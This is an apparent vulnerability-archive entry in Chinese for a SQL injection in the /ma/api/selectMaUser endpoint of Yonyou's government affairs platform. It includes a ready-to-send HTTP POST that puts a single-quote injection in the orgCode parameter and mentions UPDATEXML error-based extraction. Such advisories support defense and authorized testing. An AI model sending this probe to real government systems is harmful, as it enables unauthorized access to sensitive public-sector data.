---
title: 用友政务系统 /ma/api/selectMaUser SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 用友
product: 用友政务系统
published: '2026-04-24'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/UMU_nIbGeTJMAY64TZkx-itH_NBY_UA7F5ssW1UH42_twW1gJQMu9WM0KJKkAdlOGr8tKd1KaAG8M3JXmXEspC1Rg9Fym4D6nnNE2oxpzWYePmQ
references:
- https://ddpoc.com/DVB-2026-11141.html
---

# 用友政务系统 /ma/api/selectMaUser SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UMU_nIbGeTJMAY64TZkx-itH_NBY_UA7F5ssW1UH42_twW1gJQMu9WM0KJKkAdlOGr8tKd1KaAG8M3JXmXEspC1Rg9Fym4D6nnNE2oxpzWYePmQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：用友政务系统
- **收录日期**：2026-04-24
- **PoC 状态**：Public

## 描述

用友政务系统是用友公司面向政府机构和事业单位开发的一体化政务管理平台，涵盖预算管理、财务管理、人力资源、资产管理等多个业务模块，广泛应用于各级政府部门和公共组织。该系统采用B/S架构，支持多级组织管理、工作流程自动化、数据统计分析等功能。用友政务系统的 /ma/api/selectMaUser 接口存在SQL注入漏洞，攻击者可通过orgCode参数构造恶意SQL语句，利用UPDATEXML函数触发数据库错误，获取数据库敏感信息。

## PoC

```http
POST /ma/api/selectMaUser HTTP/1.1
Host: 
Content-Type: application/json
Content-Length: 19
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36
Accept-Encoding: gzip

{"orgCode":"0001'"}
```

独立文件：[`pocs/2026/2026_用友政务系统-ma-api-selectmauser-sql-注入漏洞.http`](../../pocs/2026/2026_用友政务系统-ma-api-selectmauser-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://ddpoc.com/DVB-2026-11141.html
